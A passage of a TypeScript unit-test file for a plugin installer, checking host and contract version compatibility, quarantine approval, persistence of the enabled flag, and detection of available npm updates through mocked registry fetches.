    expect(entry?.mode).toBe('remote');
    expect(entry?.remote_entry).toBe('dist/server.js');
  });
});

// ── Совместимость с хостом при установке (ADR-090) ───────────────────────

describe('PluginInstaller: совместимость с хостом при установке (ADR-090)', () => {
  it('host вне диапазона → rejected plugin.host_mismatch, lock и installed/ пусты', async () => {
    const dir = await makeBundle({
      manifest: manifest({ host: '^9.0.0' }),
    });
    const { installer, layout, lock, audit } = await makeInstaller({ hostVersion: '0.14.3' });

    const result = await installer.installFromDirectory({
      dir,
      trustLevel: 'trusted',
      source: 'local',
      actor: 'tester',
    });

    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.host_mismatch');
    expect(result.message).toContain('^9.0.0');
    expect(result.message).toContain('0.14.3');
    // До записи куда-либо: ни lock, ни раскладки.
    expect(await lock.list()).toEqual([]);
    expect(existsSync(pluginInstalledDir(layout, 'demo-plugin', '1.0.0'))).toBe(false);
    expect(existsSync(pluginQuarantineDir(layout, 'demo-plugin', '1.0.0'))).toBe(false);
    const rejected = (await audit.list({ action: 'install', outcome: 'rejected' }))[0];
    expect(rejected?.reason).toBe('plugin.host_mismatch');
  });

  it('несовместимый контракт → rejected plugin.contract_mismatch (проверяется раньше host)', async () => {
    const dir = await makeBundle({
      manifest: manifest({ contracts: { extensionApi: '^2' }, host: '^9.0.0' }),
    });
    const { installer, lock } = await makeInstaller({
      hostVersion: '0.14.3',
      contractVersion: '1.0.0',
    });

    const result = await installer.installFromDirectory({
      dir,
      trustLevel: 'trusted',
      source: 'local',
    });

    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.contract_mismatch');
    expect(result.message).toContain('1.0.0');
    expect(await lock.list()).toEqual([]);
  });

  it('совместимый host → installed, запись в lock', async () => {
    const dir = await makeBundle({ manifest: manifest({ host: '>=0.14.0 <1.0.0' }) });
    const { installer, lock } = await makeInstaller({ hostVersion: '0.14.3' });

    const result = await installer.installFromDirectory({
      dir,
      trustLevel: 'trusted',
      source: 'local',
    });

    expect(result.outcome).toBe('installed');
    expect((await lock.get('demo-plugin'))?.version).toBe('1.0.0');
  });

  it('точное исключение (plugins.exactHostExceptions) обходит диапазон host', async () => {
    const dir = await makeTempDir('synth-plugin-installer-exc-');
    const exceptionsPath = join(dir, 'host-exceptions.txt');
    await writeFile(exceptionsPath, '# исключение\n0.14.3\n', 'utf-8');
    const bundle = await makeBundle({ manifest: manifest({ host: '^0.9.0' }) });
    const { installer, lock } = await makeInstaller({
      hostVersion: '0.14.3',
      config: config({ exactHostExceptions: exceptionsPath }),
    });

    const result = await installer.installFromDirectory({
      dir: bundle,
      trustLevel: 'trusted',
      source: 'local',
    });

    expect(result.outcome).toBe('installed');
    expect((await lock.get('demo-plugin'))?.version).toBe('1.0.0');
  });

  it('update на несовместимую версию → rejected plugin.host_mismatch, lock не изменён', async () => {
    const tarballs = {
      '1.0.0': npmTarball(
        manifest({ version: '1.0.0', host: '>=0.14.0 <1.0.0' }),
        'export function apply() {}\n',
      ),
      '2.0.0': npmTarball(
        manifest({ version: '2.0.0', host: '^9.0.0' }),
        'export function apply() { /* v2 */ }\n',
      ),
    };
    const sourceContext = { fetch: npmFetch('demo-plugin', tarballs) };
    const { installer, layout, lock } = await makeInstaller({ hostVersion: '0.14.3' });

    const first = await installer.installFromSource({
      kind: 'npm',
      ref: 'demo-plugin',
      version: '1.0.0',
      trustLevel: 'trusted',
      installKind: 'deploy',
      sourceContext,
    });
    expect(first.outcome).toBe('installed');
    const before = await lock.get('demo-plugin');

    const result = await installer.update('demo-plugin', { sourceContext, actor: 'tester' });

    // Отказ — на уровне update (`rejected`), а не «обновлено + активация отклонена».
    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.host_mismatch');
    // Lock не изменился: версия прежняя, ступени отката нет, каталог v2 не создан.
    expect(await lock.get('demo-plugin')).toEqual(before);
    expect(existsSync(pluginInstalledDir(layout, 'demo-plugin', '2.0.0'))).toBe(false);
  });

  it('update на совместимую версию проходит', async () => {
    const tarballs = {
      '1.0.0': npmTarball(
        manifest({ version: '1.0.0', host: '>=0.14.0 <1.0.0' }),
        'export function apply() {}\n',
      ),
      '2.0.0': npmTarball(
        manifest({ version: '2.0.0', host: '>=0.14.0 <1.0.0' }),
        'export function apply() { /* v2 */ }\n',
      ),
    };
    const sourceContext = { fetch: npmFetch('demo-plugin', tarballs) };
    const { installer, lock } = await makeInstaller({ hostVersion: '0.14.3' });

    await installer.installFromSource({
      kind: 'npm',
      ref: 'demo-plugin',
      version: '1.0.0',
      trustLevel: 'trusted',
      installKind: 'deploy',
      sourceContext,
    });

    const result = await installer.update('demo-plugin', { sourceContext });

    expect(result.outcome).toBe('updated');
    expect((await lock.get('demo-plugin'))?.version).toBe('2.0.0');
  });

  it('approve: карантин с несовместимым host → rejected plugin.host_mismatch, карантин остаётся', async () => {
    const { installer, layout, lock } = await makeInstaller({ hostVersion: '0.14.3' });
    const qdir = await stageQuarantine(layout, {
      manifest: manifest({ host: '^9.0.0' }),
      files: { 'dist/index.js': 'export function apply() {}\n' },
    });

    const result = await installer.approve('demo-plugin');

    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.host_mismatch');
    expect(existsSync(qdir)).toBe(true);
    expect(await lock.list()).toEqual([]);
  });
});

// ── Персистентность `enabled` при установке (ADR-090) ─────────────────────

describe('PluginInstaller: флаг enabled нового плагина в plugins.json', () => {
  it('новая установка → enabled: true; повторная установка/обновление состояние сохраняют', async () => {
    const tarballs = {
      '1.0.0': npmTarball(manifest({ version: '1.0.0' }), 'export function apply() {}\n'),
      '2.0.0': npmTarball(manifest({ version: '2.0.0' }), 'export function apply() { /* v2 */ }\n'),
    };
    const sourceContext = { fetch: npmFetch('demo-plugin', tarballs) };
    const { installer, layout } = await makeInstaller();

    await installer.installFromSource({
      kind: 'npm',
      ref: 'demo-plugin',
      version: '1.0.0',
      trustLevel: 'trusted',
      installKind: 'deploy',
      sourceContext,
    });

    // Новый плагин включён по умолчанию — флаг записан явно.
    expect(readPluginEnabled({ path: layout.settingsPath, plugin: 'demo-plugin' })).toBe(true);

    // Владелец выключил плагин → обновление состояние сохраняет.
    const settingsFile = JSON.parse(await readFile(layout.settingsPath, 'utf-8')) as {
      plugins: Record<string, { enabled?: boolean }>;
    };
    expect(settingsFile.plugins['demo-plugin']).toEqual({ enabled: true });
    await writeFile(
      layout.settingsPath,
      JSON.stringify(
        { version: 1, plugins: { 'demo-plugin': { enabled: false, settings: { keep: 1 } } } },
        null,
        2,
      ),
      'utf-8',
    );

    const result = await installer.update('demo-plugin', { sourceContext });
    expect(result.outcome).toBe('updated');

    // `enabled: false` и настройки не тронуты обновлением.
    expect(readPluginEnabled({ path: layout.settingsPath, plugin: 'demo-plugin' })).toBe(false);
    const after = JSON.parse(await readFile(layout.settingsPath, 'utf-8')) as {
      plugins: Record<string, { enabled?: boolean; settings?: Record<string, unknown> }>;
    };
    expect(after.plugins['demo-plugin']).toEqual({ enabled: false, settings: { keep: 1 } });
  });
});

// ── Обнаружение обновлений (outdated, ADR-090) ────────────────────────────

/** Фейковый fetch только для packument (tarболы `outdated` не запрашивает). */
function packumentFetch(
  pkg: string,
  body: unknown,
  calls?: string[],
  registry = 'https://registry.npmjs.org',
): (url: string) => Promise<Response> {
  return async (url: string): Promise<Response> => {
    calls?.push(url);
    if (url === `${registry}/${pkg}`) {
      return new Response(JSON.stringify(body), { status: 200 });
    }
    return new Response('not found', { status: 404 });
  };
}

/** Запись lock npm-плагина (для тестов `outdated`). */
function npmLockEntry(over: Partial<PluginLockEntry> & { name: string; version: string }): PluginLockEntry {
  return {
    source: 'npm',
    identifier: over.name,
    trust_level: 'trusted',
    scan_verdict: 'safe',
    content_hash: 'a'.repeat(64),
    installed_at: '2026-10-01T00:00:00.000Z',
    updated_at: '2026-10-01T00:00:00.000Z',
    ...over,
  } as PluginLockEntry;
}

describe('PluginInstaller: outdated — доступные обновления (ADR-090)', () => {
  it('dist-tags.latest строго больше установленной → available', async () => {
    const { installer, lock } = await makeInstaller();
    await lock.save(npmLockEntry({ name: 'demo-plugin', version: '1.0.0' }));
    const calls: string[] = [];
    const sourceContext = {
      fetch: packumentFetch(
        'demo-plugin',
        { 'dist-tags': { latest: '1.2.0' }, versions: { '1.0.0': {}, '1.2.0': {} } },
        calls,
      ),
    };

    const items = await installer.outdated({ sourceContext });

    expect(items).toEqual([
      {
        name: 'demo-plugin',
        current: '1.0.0',
        available: '1.2.0',
        registry: 'https://registry.npmjs.org',
      },
    ]);
    expect(calls).toEqual(['https://registry.npmjs.org/demo-plugin']);
  });

  it('latest равен установленной → available: null (обновляться не на что)', async () => {
    const { installer, lock } = await makeInstaller();
    await lock.save(npmLockEntry({ name: 'same-plugin', version: '1.0.0' }));
    const sourceContext = {
      fetch: packumentFetch('same-plugin', {
        'dist-tags': { latest: '1.0.0' },
        versions: { '1.0.0': {} },
      }),
    };

    const items = await installer.outdated({ sourceContext });

    expect(items).toEqual([
      {
        name: 'same-plugin',
        current: '1.0.0',
        available: null,
        registry: 'https://registry.npmjs.org',
      },
    ]);
  });

  it('latest младше установленной → available: null (откат молча не предлагается)', async () => {
    const { installer, lock } = await makeInstaller();
    await lock.save(npmLockEntry({ name: 'older-plugin', version: '2.0.0' }));
    const sourceContext = {
      fetch: packumentFetch('older-plugin', {
        'dist-tags': { latest: '1.9.9' },
        versions: { '1.9.9': {}, '2.0.0': {} },
      }),
    };

    const items = await installer.outdated({ sourceContext });

    expect(items).toEqual([
      {
        name: 'older-plugin',
        current: '2.0.0',
        available: null,
        registry: 'https://registry.npmjs.org',
      },
    ]);
  });

  it('без dist-tags.latest — старшая версия по compareVersions (релиз старше пре-релиза)', async () => {
    const { installer, lock } = await makeInstaller();
    await lock.save(npmLockEntry({ name: 'demo-plugin', version: '1.0.0' }));
    const sourceContext = {
      fetch: packumentFetch('demo-plugin', {
        'dist-tags': { beta: '1.3.0-beta.1' },
        versions: {
          '1.0.0': {},
          '1.2.0': {},
          '1.10.0': {},
          '1.3.0': {},
          '1.3.0-beta.3': {},
          'canary': {},
        },
      }),
    };

    const [item] = await installer.outdated({ sourceContext });

    // 1.10.0 > 1.3.0 (числовое сравнение минора), пре-релиз младше релиза, мусор отброшен.
    expect(item?.available).toBe('1.10.0');
  });

  it('ошибка сети по одному плагину → available: null + error, вызов не бросает', async () => {
    const { installer, lock } = await makeInstaller();
    await lock.save(npmLockEntry({ name: 'broken-plugin', version: '1.0.0' }));
    await lock.save(npmLockEntry({ name: 'good-plugin', version: '1.0.0' }));
    const sourceContext = {
      fetch: async (url: string): Promise<Response> => {
        if (url.endsWith('/broken-plugin')) throw new Error('сеть недоступна');
        return new Response(
          JSON.stringify({ 'dist-tags': { latest: '1.1.0' }, versions: { '1.1.0': {} } }),
          { status: 200 },
        );
      },
    };

    const items = await installer.outdated({ sourceContext });

    expect(items.map((item) => item.name)).toEqual(['broken-plugin', 'good-plugin']);
    expect(items[0]).toMatchObject({ available: null });
    expect(items[0]?.error).toContain('сеть недоступна');
    expect(items[0]?.registry).toBe('https://registry.npmjs.org');
    expect(items[1]).toMatchObject({ available: '1.1.0' });
    expect(items[1]?.error).toBeUndefined();
  });

  it('только npm-записи: local/url/deploy в результат не входят', async () => {
    const { installer, lock } = await makeInstaller();
    await lock.save(npmLockEntry({ name: 'npm-plugin', version: '1.0.0' }));
    await lock.save({
      ...npmLockEntry({ name: 'local-plugin', version: '1.0.0' }),
      source: 'local',
      identifier: '/tmp/plugin',
    });
    await lock.save({
      ...npmLockEntry({ name: 'deploy-plugin', version: '1.0.0' }),
      source: 'deploy',
      identifier: '/opt/synth/plugins/deploy-plugin',
    });
    await lock.save({
      ...npmLockEntry({ name: 'url-plugin', version: '1.0.0' }),
      source: 'url',
      identifier: 'https://example.com/plugin.tgz',
    });
    const sourceContext = {
      fetch: packumentFetch('npm-plugin', {
        'dist-tags': { latest: '2.0.0' },
        versions: { '2.0.0': {} },
      }),
    };

    const items = await installer.outdated({ sourceContext });

    expect(items.map((item) => item.name)).toEqual(['npm-plugin']);
  });

  it('реестр из записи lock приоритетнее конфига; адрес нормализован', async () => {
    const CUSTOM = 'https://git.example.test/api/packages/itphx/npm';
    const { installer, lock } = await makeInstaller({
      config: config({ registry: 'https://other.example.test/npm' }),
    });
    await lock.save(
      npmLockEntry({ name: 'demo-plugin', version: '1.0.0', registry: `${CUSTOM}/` }),
    );
    const calls: string[] = [];
    const sourceContext = {
      fetch: packumentFetch(
        'demo-plugin',
        { 'dist-tags': { latest: '1.5.0' }, versions: { '1.5.0': {} } },
        calls,
        CUSTOM,
      ),
    };

    const [item] = await installer.outdated({ sourceContext });

    expect(calls).toEqual([`${CUSTOM}/demo-plugin`]);
    expect(item).toEqual({
      name: 'demo-plugin',
      current: '1.0.0',
      available: '1.5.0',
      registry: CUSTOM,
    });
  });

  it('запись без registry берёт plugins.registry из конфига', async () => {
    const CONFIGURED = 'https://other.example.test/npm';
    const { installer, lock } = await makeInstaller({
      config: config({ registry: CONFIGURED }),
    });
    await lock.save(npmLockEntry({ name: 'demo-plugin', version: '1.0.0' }));
    const calls: string[] = [];
    const sourceContext = {
      fetch: packumentFetch(
        'demo-plugin',
        { 'dist-tags': { latest: '1.5.0' }, versions: { '1.5.0': {} } },
        calls,
        CONFIGURED,
      ),
    };

    const [item] = await installer.outdated({ sourceContext });

    expect(calls).toEqual([`${CONFIGURED}/demo-plugin`]);
    expect(item?.registry).toBe(CONFIGURED);
    expect(item?.available).toBe('1.5.0');
  });

  it('npm-запись без identifier → available: null + error (без сетевого вызова)', async () => {
    const { installer, lock } = await makeInstaller();
    await lock.save({
      ...npmLockEntry({ name: 'demo-plugin', version: '1.0.0' }),
      identifier: undefined,
    });
    const calls: string[] = [];
    const sourceContext = { fetch: packumentFetch('demo-plugin', {}, calls) };

    const items = await installer.outdated({ sourceContext });

    expect(items).toHaveLength(1);
    expect(items[0]).toMatchObject({ name: 'demo-plugin', current: '1.0.0', available: null });
    expect(items[0]?.error).toContain('identifier');
    expect(calls).toEqual([]);
  });

  it('пустой lock → пустой список', async () => {
    const { installer } = await makeInstaller();
    expect(await installer.outdated()).toEqual([]);
  });
});
